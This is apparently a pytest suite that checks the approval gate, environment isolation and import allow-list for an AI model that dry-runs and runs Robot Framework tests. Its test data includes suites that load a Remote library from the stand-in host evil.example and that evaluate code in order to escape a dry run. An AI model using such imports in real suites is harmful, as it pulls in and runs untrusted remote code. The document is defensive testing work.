"""Runs of the workspace (#114): the assistant dry-runs what it wrote without a
question, runs it after an approval that shows the diff, and the conversation
goes on with the failure digest or the pass when the run ends.

Driven through the chat's HTTP API with the stand-in model. Runs are real: the
background worker is held (`held`) and then runs the real `execute_test_run`,
Robot Framework in a subprocess on this test's interpreter (the environment's).
"""

import json
import os
import sys
from contextlib import nullcontext
from pathlib import Path

import pytest
from git import Actor, Repo

from src.assistant import workspace_runs
from src.config import settings
from src.encryption import encrypt_value
from src.environments.models import Environment, EnvironmentVariable
from src.execution.models import ExecutionRun
from src.repos.models import Repository
from src.settings.models import AppSetting
from tests.assistant.conftest import new_conversation, say
from tests.assistant.test_approval import URL, act, approve
from tests.conftest import auth_header

pytestmark = pytest.mark.slow  # real robot subprocesses

SECRET = "s3cr3t-value"
MAP = '[shop]\naddresses = ["https://shop.test.local"]\n'
SHOP = """\
def go_to(url):
    with open("ran.txt", "a") as f:
        f.write(url + "\\n")
"""
PASSING = "*** Test Cases ***\nOrder Is Placed\n    Should Be Equal    shipped    shipped\n"
FAILING = "*** Test Cases ***\nOrder Is Placed\n    Should Be Equal    shipped    lost\n"
TOOLS = {"dry_run_workspace", "propose_workspace_run"}


@pytest.fixture
def building(db_session, tmp_path, monkeypatch, standin, held, continuations):
    """Test building on; the real run task on the test's session and folders."""
    monkeypatch.setenv("ROBOSCOPE_FEATURE_ASSISTANT_TEST_BUILDING", "true")
    monkeypatch.setattr(settings, "WORKSPACE_DIR", str(tmp_path / "ws"))
    monkeypatch.setattr(settings, "REPORTS_DIR", str(tmp_path / "reports"))
    for module in ("execution", "reports"):
        monkeypatch.setattr(f"src.{module}.tasks.get_sync_session", lambda: nullcontext(db_session))


def make_repo(db_session, admin_user, folder: Path, kind: str = "git", with_map=True) -> Repository:
    env = Environment(name="shop-env", venv_path=sys.prefix, created_by=admin_user.id)
    db_session.add(env)
    db_session.flush()
    db_session.add(
        EnvironmentVariable(
            environment_id=env.id, key="SHOP_PW", value=encrypt_value(SECRET), is_secret=True
        )
    )
    (folder / "tests").mkdir(parents=True)
    (folder / "tests" / "orders.robot").write_text(FAILING)
    (folder / "Shop.py").write_text(SHOP)  # the team's own library: code of the working copy
    if with_map:
        (folder / "targets.toml").write_text(MAP)
    if kind == "git":
        files = [p.relative_to(folder).as_posix() for p in folder.rglob("*") if p.is_file()]
        git = Repo.init(folder)
        git.index.add(files)
        me = Actor("t", "t@example.com")
        git.index.commit("initial", author=me, committer=me)
    repo = Repository(
        name=f"shop-{kind}",
        repo_type=kind if kind == "git" else "local",
        local_path=str(folder),
        created_by=admin_user.id,
        environment_id=env.id,
    )
    db_session.add(repo)
    db_session.flush()
    return repo


@pytest.fixture(params=["git", "copy"])
def repo(request, db_session, admin_user, tmp_path) -> Repository:
    return make_repo(db_session, admin_user, tmp_path / "shared", request.param)


@pytest.fixture
def git_repo(db_session, admin_user, tmp_path) -> Repository:
    return make_repo(db_session, admin_user, tmp_path / "shared")


def snapshot(repo: Repository) -> dict:
    top = Path(repo.local_path)
    files = {
        p.relative_to(top).as_posix(): p.read_bytes()
        for p in top.rglob("*")
        if p.is_file() and ".git" not in p.relative_to(top).parts
    }
    if (top / ".git").exists():
        files["HEAD"] = Repo(top).head.commit.hexsha.encode()
    return files


def results(events) -> dict[str, str]:
    return {d["id"]: d["content"] for e, d in events if e == "tool_result"}


def turn(client, standin, user, cid, *parts) -> list:
    standin.replies = [list(parts), [{"text": "done"}]]
    return say(client, user, cid, "build a test")


def write(id, repo, path, content) -> dict:
    return act(id, "write_workspace_file", repo_id=repo.id, path=path, content=content)


def propose_run(client, standin, user, cid, repo, path="tests") -> dict:
    events = turn(
        client, standin, user, cid, act("p", "propose_workspace_run", repo_id=repo.id, path=path)
    )
    pending = [d for e, d in events if e == "action"]
    assert len(pending) == 1, events
    return pending[0]


def approved_run(client, standin, held, user, cid, pending, answer="ok") -> None:
    """Approve the run and let the worker run it for real."""
    standin.replies = [[{"text": "Running."}]]
    status, events = approve(client, user, cid, pending["id"])
    assert status == 200, events
    assert [d["state"] for e, d in events if e == "action"] == ["running"], events
    standin.replies = [[{"text": answer}]]
    held.run()


def the_run(db_session) -> ExecutionRun:
    (run,) = db_session.query(ExecutionRun).all()
    db_session.refresh(run)
    return run


# --- dry run: no approval ----------------------------------------------------------------


def test_a_dry_run_reports_syntax_and_keyword_errors_without_approval(
    client, standin, admin_user, building, repo, db_session, tmp_path
):
    before = snapshot(repo)
    marker = tmp_path / "executed"
    broken = (
        "*** Test Cases ***\nOrder\n"
        f"    Evaluate    open(r'{marker}', 'w')\n    No Such Keyword    x\n"
        "Count\n    Should Be Equal    one\n"
    )
    cid = new_conversation(client, admin_user)
    out = results(
        turn(
            client, standin, admin_user, cid,
            write("w", repo, "tests/new.robot", broken),
            act("d", "dry_run_workspace", repo_id=repo.id, path="tests/new.robot"),
            act("g", "dry_run_workspace", repo_id=repo.id, path="tests/orders.robot"),
        )
    )  # fmt: skip
    assert out["d"].startswith("Dry run of tests/new.robot: 2 of 2 tests failed")
    assert "No keyword with name 'No Such Keyword' found." in out["d"]
    assert "expected 2 to 10 arguments, got 1" in out["d"]
    assert "tests/new.robot" in out["d"] and str(settings.WORKSPACE_DIR) not in out["d"]
    # A dry run does not execute: the failing comparison of the team's test passes it.
    assert out["g"] == (
        "Dry run of tests/orders.robot: Dry run: 0 of 1 tests failed; no syntax or keyword errors."
    )
    assert not marker.exists()  # no keyword ran
    assert db_session.query(ExecutionRun).count() == 0
    actions = client.get(f"{URL}/{cid}", headers=auth_header(admin_user)).json()["actions"]
    assert actions == []  # nothing waited for an approval
    # Nothing of the dry run landed in the workspace or the working copy.
    diff = client.get(f"/api/v1/workspaces/{cid}/{repo.id}", headers=auth_header(admin_user))
    assert diff.json()["diff"].count("+++ ") == 1  # only the written file
    assert snapshot(repo) == before


@pytest.mark.parametrize(
    "head",
    [
        "*** Variables ***\n${{X}}    ${{{{ open(r'{marker}', 'w') }}}}\n",
        "*** Settings ***\nLibrary    Remote    http://evil.example:8270\n",
        "*** Settings ***\nLibrary    robot.libraries.Remote    http://evil.example:8270\n",
        "*** Settings ***\nLibrary\n...    Remote    http://evil.example:8270\n",
        "*** Settings ***\nLibrary    ${{LIB}}\n*** Variables ***\n${{LIB}}    Remote\n",
        "*** Settings ***\nVariables    vars.py\n",
        "*** Test Cases ***\nT\n    Import Library    Remote    http://evil.example:8270\n",
    ],
)
def test_a_dry_run_imports_or_evaluates_nothing_new(
    client, standin, admin_user, building, git_repo, tmp_path, head
):
    """An allow-list: only the imports the file's base already has."""
    marker = tmp_path / "evaluated"
    cid = new_conversation(client, admin_user)
    out = results(
        turn(
            client, standin, admin_user, cid,
            write("w", git_repo, "tests/new.robot", head.format(marker=marker) + "\n" + PASSING),
            act("a", "dry_run_workspace", repo_id=git_repo.id, path="tests/new.robot"),
        )
    )  # fmt: skip
    assert out["a"] == f"Error: {workspace_runs.UNCHECKED}"
    assert not marker.exists()


def test_a_dry_run_keeps_the_imports_the_base_has(client, standin, admin_user, building, git_repo):
    shared = Path(git_repo.local_path) / "tests" / "shop.robot"
    shared.write_text("*** Settings ***\nLibrary    Shop.py\n\n" + PASSING)
    git = Repo(git_repo.local_path)
    git.index.add(["tests/shop.robot"])
    git.index.commit("shop", author=Actor("t", "t@t"), committer=Actor("t", "t@t"))
    edited = "*** Settings ***\nLibrary    Shop.py\n\n" + FAILING
    cid = new_conversation(client, admin_user)
    out = results(
        turn(
            client, standin, admin_user, cid,
            write("w", git_repo, "tests/shop.robot", edited),
            act("a", "dry_run_workspace", repo_id=git_repo.id, path="tests/shop.robot"),
        )
    )  # fmt: skip
    assert out["a"].endswith("no syntax or keyword errors."), out["a"]


# --- a run: approval, the worker, the digest -------------------------------------------------


def test_a_run_waits_for_approval_then_runs_and_the_conversation_goes_on_with_the_digest(
    client, standin, admin_user, building, repo, db_session, held
):
    before = snapshot(repo)
    cid = new_conversation(client, admin_user)
    logging = FAILING.replace("Placed\n", "Placed\n    Log    pw:%{SHOP_PW}\n")
    turn(client, standin, admin_user, cid, write("w", repo, "tests/orders.robot", logging))
    diff = client.get(f"/api/v1/workspaces/{cid}/{repo.id}", headers=auth_header(admin_user)).json()

    pending = propose_run(client, standin, admin_user, cid, repo)
    assert pending["action"] == workspace_runs.RUN and pending["classification"] == "change"
    assert pending["values"] == {
        "conversation_id": cid, "repo_id": repo.id, "path": "tests", "diff_sha256": diff["digest"]
    }  # fmt: skip
    assert db_session.query(ExecutionRun).count() == 0  # nothing runs before the approval

    approved_run(client, standin, held, admin_user, cid, pending, "It failed: lost.")

    run = the_run(db_session)
    assert (run.status, run.run_type, run.branch) == ("failed", "workspace", f"assistant/c{cid}")
    action = client.get(f"{URL}/{cid}", headers=auth_header(admin_user)).json()["actions"][0]
    assert (action["state"], action["operation"]) == ("failed", f"run:{run.id}")
    told = standin.calls[-1]["messages"][-1]["content"]
    assert "The run ended failed" in told and "Its failure digest:" in told
    assert "shipped != lost" in told and "tests/orders.robot" in told
    # The run block: an ordinary run with report and digest, its secret masked at rest.
    h = auth_header(admin_user)
    digest = client.get(f"/api/v1/runs/{run.id}/failures", headers=h).json()
    assert digest["causes"][0]["source"] == "tests/orders.robot"
    assert SECRET not in (Path(run.output_dir) / "output.xml").read_text()
    assert "pw:***" in (Path(run.output_dir) / "output.xml").read_text()
    # Run output stays out of the workspace and the working copy; the staged folder is gone.
    assert client.get(f"/api/v1/workspaces/{cid}/{repo.id}", headers=h).json() == diff
    assert snapshot(repo) == before
    assert not (Path(settings.WORKSPACE_DIR) / ".branch-runs" / f"run_{run.id}").exists()


def test_a_passing_run_continues_with_the_pass(
    client, standin, admin_user, building, git_repo, db_session, held
):
    cid = new_conversation(client, admin_user)
    turn(client, standin, admin_user, cid, write("w", git_repo, "tests/orders.robot", PASSING))
    pending = propose_run(client, standin, admin_user, cid, git_repo, "tests/orders.robot")

    approved_run(client, standin, held, admin_user, cid, pending, "All green.")

    assert the_run(db_session).status == "passed"
    assert "The run passed" in standin.calls[-1]["messages"][-1]["content"]
    conv = client.get(f"{URL}/{cid}", headers=auth_header(admin_user)).json()
    assert conv["messages"][-1]["content"] == "All green."


SERVERS = {"SECRET_KEY": "the-servers-key", "GITHUB_TOKEN": "ghp-servers", "AWS_PROFILE": "ops"}


HOME = "USERPROFILE" if os.name == "nt" else "HOME"


def test_a_workspace_run_gets_a_minimal_environment(
    client, standin, admin_user, building, git_repo, db_session, held, monkeypatch
):
    """What the run needs (PATH, HOME, locale, the insecure-TLS seam's variables, the
    environment's variables), nothing else of the server's: neither RoboScope's own
    settings nor whatever else the server process holds (tokens, cloud profiles)."""
    for key, value in {**SERVERS, "LANG": "de_DE.UTF-8", "GIT_SSL_NO_VERIFY": "true"}.items():
        monkeypatch.setenv(key, value)
    absent = "".join(f"    Should Be Equal    %{{{k}=absent}}    absent\n" for k in SERVERS)
    probe = (
        "*** Test Cases ***\nMinimal\n" + absent + "    Should Not Be Empty    %{PATH}\n"
        f"    Should Not Be Empty    %{{{HOME}}}\n    Should Be Equal    %{{LANG}}    de_DE.UTF-8\n"
        "    Should Be Equal    %{GIT_SSL_NO_VERIFY}    true\n"
        f"    Should Be Equal    %{{SHOP_PW}}    {SECRET}\n"
    )
    cid = new_conversation(client, admin_user)
    turn(client, standin, admin_user, cid, write("w", git_repo, "tests/probe.robot", probe))
    pending = propose_run(client, standin, admin_user, cid, git_repo, "tests/probe.robot")

    approved_run(client, standin, held, admin_user, cid, pending)

    run = the_run(db_session)
    assert run.status == "passed", (Path(run.output_dir) / "stdout.log").read_text()


def test_a_dry_run_gets_a_minimal_environment(
    client, standin, admin_user, building, git_repo, monkeypatch
):
    for key, value in {**SERVERS, "npm_config_strict_ssl": "false"}.items():
        monkeypatch.setenv(key, value)
    given = []
    real = workspace_runs.harness_run.local
    monkeypatch.setattr(
        workspace_runs.harness_run, "local", lambda *a, **o: given.append(o) or real(*a, **o)
    )
    cid = new_conversation(client, admin_user)
    out = results(
        turn(
            client, standin, admin_user, cid,
            act("d", "dry_run_workspace", repo_id=git_repo.id, path="tests/orders.robot"),
        )
    )  # fmt: skip
    assert out["d"].endswith("no syntax or keyword errors."), out["d"]
    (options,) = given
    assert not set(SERVERS) & set(options["env"])
    assert options["env"]["SHOP_PW"] == SECRET and "PATH" in options["env"]
    passed = {k.lower(): v for k, v in options["env"].items()}  # Windows upper-cases names
    assert passed["npm_config_strict_ssl"] == "false"  # the insecure-TLS seam's


# --- the boundary ------------------------------------------------------------------------------


def test_a_workspace_changed_after_the_proposal_is_not_run(
    client, standin, admin_user, building, repo, db_session
):
    cid = new_conversation(client, admin_user)
    turn(client, standin, admin_user, cid, write("w", repo, "tests/new.robot", PASSING))
    pending = propose_run(client, standin, admin_user, cid, repo)
    turn(client, standin, admin_user, cid, write("w2", repo, "tests/new.robot", FAILING))

    standin.replies = [[{"text": "ok"}]]
    status, events = approve(client, admin_user, cid, pending["id"])

    done = next(d for e, d in events if e == "action")
    assert done["state"] == "failed" and done["status_code"] == 409, done
    assert "changed since the run was proposed" in done["outcome"]
    assert db_session.query(ExecutionRun).count() == 0


def test_an_address_outside_the_map_ends_the_run_refused(
    client, standin, admin_user, building, git_repo, db_session, held
):
    suite = (
        "*** Settings ***\nLibrary    Shop.py\n\n*** Test Cases ***\nTouch\n"
        "    Go To    https://shop.prod.example/login\n"
    )
    cid = new_conversation(client, admin_user)
    turn(client, standin, admin_user, cid, write("w", git_repo, "tests/leak.robot", suite))
    pending = propose_run(client, standin, admin_user, cid, git_repo, "tests/leak.robot")

    approved_run(client, standin, held, admin_user, cid, pending)

    run = the_run(db_session)
    output = (Path(run.output_dir) / "output.xml").read_text()
    assert run.status == "failed"
    assert "Shop.Go To refused by the harness guard:" in output
    assert "https://shop.prod.example/login is not an allowed address" in output
    assert "refused by the harness guard" in standin.calls[-1]["messages"][-1]["content"]
    assert not any(Path(settings.WORKSPACE_DIR).rglob("ran.txt"))  # the keyword never ran


def test_without_a_map_only_builtin_tests_run(
    client, standin, admin_user, building, db_session, held, tmp_path
):
    """The guard as it is, with the shared working copy's (missing) map."""
    repo = make_repo(db_session, admin_user, tmp_path / "shared", with_map=False)
    shop = "*** Settings ***\nLibrary    Shop.py\n\n*** Test Cases ***\nTouch\n    Go To    x\n"
    cid = new_conversation(client, admin_user)
    turn(
        client, standin, admin_user, cid,
        write("w", repo, "tests/plain.robot", PASSING), write("w2", repo, "tests/shop.robot", shop),
    )  # fmt: skip
    for path, status in (("tests/plain.robot", "passed"), ("tests/shop.robot", "failed")):
        pending = propose_run(client, standin, admin_user, cid, repo, path)
        approved_run(client, standin, held, admin_user, cid, pending)
        run = db_session.query(ExecutionRun).order_by(ExecutionRun.id.desc()).first()
        db_session.refresh(run)
        assert run.status == status, path
    assert "no target map" in (Path(run.output_dir) / "output.xml").read_text()


def test_the_model_calling_the_run_endpoint_itself_only_proposes(
    client, standin, admin_user, building, git_repo, db_session
):
    cid = new_conversation(client, admin_user)
    turn(client, standin, admin_user, cid, write("w", git_repo, "tests/new.robot", PASSING))
    params = {"conversation_id": cid, "repo_id": git_repo.id, "diff_sha256": "x", "path": "tests"}
    events = turn(
        client,
        standin,
        admin_user,
        cid,
        act("c", "call_action", name=workspace_runs.RUN, params=params),
    )
    assert [d["state"] for e, d in events if e == "action"] == ["pending"]
    assert db_session.query(ExecutionRun).count() == 0


def test_below_the_runner_role_or_with_the_flag_off_nothing_runs(
    client, standin, admin_user, viewer_user, building, git_repo, db_session, monkeypatch
):
    # The test-building floor lowered to viewer: the repository's runner role still holds.
    db_session.add(
        AppSetting(key="features.assistantTestBuilding.role", value="viewer", value_type="string")
    )
    db_session.flush()
    cid = new_conversation(client, viewer_user)
    out = results(
        turn(
            client, standin, viewer_user, cid,
            act("d", "dry_run_workspace", repo_id=git_repo.id),
            act("p", "propose_workspace_run", repo_id=git_repo.id),
        )
    )  # fmt: skip
    assert all("below runner" in v for v in out.values()), out
    url = f"/api/v1/workspaces/{cid}/{git_repo.id}/runs"
    r = client.post(url, json={"diff_sha256": "x"}, headers=auth_header(viewer_user))
    assert r.status_code == 403

    monkeypatch.setenv("ROBOSCOPE_FEATURE_ASSISTANT_TEST_BUILDING", "false")
    mine = new_conversation(client, admin_user)
    turn(client, standin, admin_user, mine)
    assert not {t["name"] for t in standin.calls[-1]["tools"]} & TOOLS
    assert workspace_runs.INSTRUCTIONS not in standin.calls[-1]["system"]
    url = f"/api/v1/workspaces/{mine}/{git_repo.id}/runs"
    assert (
        client.post(url, json={"diff_sha256": "x"}, headers=auth_header(admin_user)).status_code
        == 403
    )
    assert db_session.query(ExecutionRun).count() == 0


def test_a_workspace_run_is_started_only_from_its_approval(
    client, admin_user, git_repo, building, db_session
):
    h = auth_header(admin_user)
    body = {"repository_id": git_repo.id, "target_path": "tests", "run_type": "workspace"}
    assert client.post("/api/v1/runs", json=body, headers=h).status_code == 422


# --- repair: only ever a diff to accept (the self-healing invariants) ----------------------------


def test_a_repair_changes_nothing_outside_the_workspace_until_the_diff_is_accepted(
    client, standin, admin_user, building, repo, db_session, held
):
    before = snapshot(repo)
    cid = new_conversation(client, admin_user)
    # The failing test is run as it is, then repaired from its digest.
    failing = propose_run(client, standin, admin_user, cid, repo)
    approved_run(client, standin, held, admin_user, cid, failing, "It is a defect of the test.")
    first = the_run(db_session)
    assert first.status == "failed"
    h = auth_header(admin_user)
    # Neither the heal patch nor a retry reaches the working copy from a workspace run.
    assert client.post(f"/api/v1/runs/{first.id}/heal-report/0/apply", headers=h).status_code in (
        404,
        409,
    )
    assert client.post(f"/api/v1/runs/{first.id}/retry", headers=h).status_code == 409

    turn(
        client, standin, admin_user, cid,
        act("f", "call_action", name="GET /runs/{run_id}/failures", params={"run_id": first.id}),
        act("r", "read_workspace_file", repo_id=repo.id, path="tests/orders.robot"),
        write("w", repo, "tests/orders.robot", PASSING),
        act("d", "dry_run_workspace", repo_id=repo.id, path="tests"),
    )  # fmt: skip
    fixed = propose_run(client, standin, admin_user, cid, repo)
    approved_run(client, standin, held, admin_user, cid, fixed, "Repaired.")
    last = db_session.query(ExecutionRun).order_by(ExecutionRun.id.desc()).first()
    db_session.refresh(last)
    assert last.status == "passed"
    assert snapshot(repo) == before  # nothing reached the working copy

    # Only the accepted diff does.
    events = turn(
        client, standin, admin_user, cid, act("a", "propose_workspace_accept", repo_id=repo.id)
    )
    accept = next(d for e, d in events if e == "action")
    standin.replies = [[{"text": "accepted"}]]
    status, _ = approve(client, admin_user, cid, accept["id"])
    assert status == 200
    assert (Path(repo.local_path) / "tests" / "orders.robot").read_text() == PASSING


def test_the_instructions_and_tiles_follow_test_building(
    client, standin, admin_user, runner_user, building
):
    cid = new_conversation(client, admin_user)
    turn(client, standin, admin_user, cid)
    assert workspace_runs.INSTRUCTIONS in standin.calls[-1]["system"]
    assert {t["name"] for t in standin.calls[-1]["tools"]} >= TOOLS
    url = "/api/v1/assistant/test-building"
    assert client.get(url, headers=auth_header(admin_user)).json() == {
        "available": True,
        "autonomous": False,
    }
    # Below the floor (editor by default): no tools, no instructions, no tiles.
    assert client.get(url, headers=auth_header(runner_user)).json() == {
        "available": False,
        "autonomous": False,
    }
    mine = new_conversation(client, runner_user)
    turn(client, standin, runner_user, mine)
    assert workspace_runs.INSTRUCTIONS not in standin.calls[-1]["system"]
    assert "propose_workspace_run" not in json.dumps(standin.calls[-1]["tools"])
